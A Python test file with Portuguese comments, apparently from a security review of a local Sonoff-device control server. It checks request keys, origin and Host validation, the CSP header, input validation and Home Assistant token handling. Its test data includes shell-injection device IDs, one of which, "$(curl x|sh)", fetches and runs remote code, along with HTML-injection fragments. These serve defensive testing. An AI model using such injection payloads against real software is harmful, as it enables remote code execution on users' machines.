"""Proteções do servidor do Studio (revisão de segurança de 28/11/2026)."""

import json
import shlex
import socket

import pytest

import sonoff
from test_home_assistant import TOKEN, HASimulado


def bruto(c, texto):
    """Envia uma requisição HTTP crua e devolve o código de status."""
    porta = int(c.base.rsplit(":", 1)[1])
    with socket.create_connection(("127.0.0.1", porta), timeout=5) as s:
        s.sendall(texto.encode())
        return int(s.recv(4096).split(b" ", 2)[1])


# ------------------------------------------------------------------ chave da execução

def test_comando_sem_chave_e_recusado(servidor):
    c = servidor()
    status, r, _ = c.req("POST", "/api/dispositivos/procurar", {}, {"X-Studio-Chave": None})
    assert status == 403 and "chave" in r["erro"]
    status, _, _ = c.req("POST", "/api/dispositivos/procurar", {}, {"X-Studio-Chave": "chute"})
    assert status == 403


def test_comando_sem_corpo_tambem_exige_chave(servidor):
    c = servidor()
    status, _, _ = c.req("POST", "/api/configuracoes", None, {"X-Studio-Chave": None})
    assert status == 403


def test_pagina_entrega_a_chave_e_leitura_nao_exige(servidor):
    c = servidor()
    status, html, h = c.get("/", bruto=True)
    assert status == 200 and c.app.chave.encode() in html and b"__CHAVE_STUDIO__" not in html
    assert h["Cache-Control"] == "no-store"
    status, _, _ = c.req("GET", "/api/estado")
    assert status == 200


def test_chave_muda_a_cada_execucao(servidor):
    assert servidor().app.chave != servidor().app.chave


# ------------------------------------------------------------------ origem e cabeçalhos

def test_origem_de_outra_porta_local_e_recusada(servidor):
    c = servidor()
    porta = c.base.rsplit(":", 1)[1]
    status, r, _ = c.req("POST", "/api/dispositivos/procurar", {}, {"Origin": "http://localhost:3000"})
    assert status == 403 and "origem" in r["erro"]
    status, _, _ = c.req("POST", "/api/eventos", {}, {"Origin": f"http://127.0.0.1:{porta}"})
    assert status == 405                                  # passou da checagem de origem (rota só aceita GET)


def test_host_ipv6_local_e_aceito(servidor):
    c = servidor()
    porta = c.base.rsplit(":", 1)[1]
    assert bruto(c, f"GET /api/estado HTTP/1.1\r\nHost: [::1]:{porta}\r\nConnection: close\r\n\r\n") == 200
    assert bruto(c, "GET /api/estado HTTP/1.1\r\nHost: evil.example\r\nConnection: close\r\n\r\n") == 403


@pytest.mark.parametrize("valor", ["-1", "abc"])
def test_content_length_invalido(servidor, valor):
    c = servidor()
    porta = c.base.rsplit(":", 1)[1]
    pedido = (f"POST /api/dispositivos/procurar HTTP/1.1\r\nHost: 127.0.0.1:{porta}\r\n"
              f"X-Studio-Chave: {c.app.chave}\r\nContent-Type: application/json\r\n"
              f"Content-Length: {valor}\r\nConnection: close\r\n\r\n")
    assert bruto(c, pedido) == 400


def test_csp_completa(servidor):
    _, _, h = servidor().get("/", bruto=True)
    csp = h["Content-Security-Policy"]
    for diretiva in ("default-src 'self'", "form-action 'self'", "base-uri 'none'", "object-src 'none'",
                     "frame-ancestors 'none'"):
        assert diretiva in csp


# ------------------------------------------------------------------ entradas

@pytest.mark.parametrize("corpo,trecho", [
    ({"ip": "evil.example/x?"}, "IP inválido"),
    ({"ip": "192.168.0.50", "porta": 70000}, "porta inválida"),
    ({"ip": "192.168.0.50", "id": "1000abcdef'$(id)"}, "10 caracteres"),
])
def test_adicionar_valida_ip_porta_e_id(servidor, corpo, trecho):
    status, r, _ = servidor().post("/api/dispositivos", corpo)
    assert status == 400 and trecho in r["erro"]


def test_aparelho_com_id_falso_nao_e_cadastrado(servidor, sims):
    sim = sims.diy(deviceid="1000abcdef'$(curl x|sh)'", exige_id=False)
    c = servidor()
    status, r, _ = c.post("/api/dispositivos", {"ip": "127.0.0.1", "porta": sim.porta})
    assert status == 502 and "fora do formato" in r["erro"]
    _, lista, _ = c.get("/api/dispositivos")
    assert lista["dispositivos"] == []


def test_comandos_curl_seguros_para_colar_no_terminal(servidor, sims):
    sim = sims.diy()
    c = servidor()
    c.post("/api/dispositivos", {"ip": "127.0.0.1", "porta": sim.porta, "id": sim.deviceid})
    _, d, _ = c.get(f"/api/dispositivos/{sim.deviceid}")
    partes = shlex.split(d["api_local"]["ligar"])
    assert partes[:3] == ["curl", "-X", "POST"]
    assert partes[3] == f"http://127.0.0.1:{sim.porta}/zeroconf/switch"
    assert json.loads(partes[5]) == {"deviceid": sim.deviceid, "data": {"switch": "on"}}


def test_importacao_ignora_dados_adulterados(servidor, isolado):
    sonoff.ARQUIVO_MYSONOFF.write_text("# x\n\n```json\n" + json.dumps({"dispositivos": [
        {"id": "nao-e-id'<b>", "rede": {"ip": "192.168.0.9"}},
        {"id": "1000cccccc", "rede": {"ip": "192.168.0.10", "porta_api": "<form action=//x>",
                                      "sinal_dbm": "<img src=x>"}},
    ]}) + "\n```\n")
    c = servidor()
    assert c.app.servicos.importar_mysonoff() == 1
    _, lista, _ = c.get("/api/dispositivos")
    d = lista["dispositivos"][0]
    assert d["id"] == "1000cccccc" and d["rssi"] is None and d["porta"] == sonoff.PORTA_DIY


# ------------------------------------------------------------------ token do Home Assistant

def test_token_nao_vai_para_outro_endereco_sem_ser_informado_de_novo(servidor):
    h, intruso = HASimulado(), HASimulado(token="outro-token-qualquer-000000000000")
    try:
        c = servidor()
        c.post("/api/home-assistant", {"url": h.url, "token": TOKEN})
        status, r, _ = c.post("/api/home-assistant", {"url": intruso.url})
        assert status == 400 and "informe o token novamente" in r["erro"]
        assert not any(TOKEN in (a or "") for a in intruso.autorizacoes)
        status, r, _ = c.post("/api/home-assistant", {"url": intruso.url, "token": "outro-token-qualquer-000000000000"})
        assert status == 200 and r["conectado"] is True
    finally:
        h.parar()
        intruso.parar()
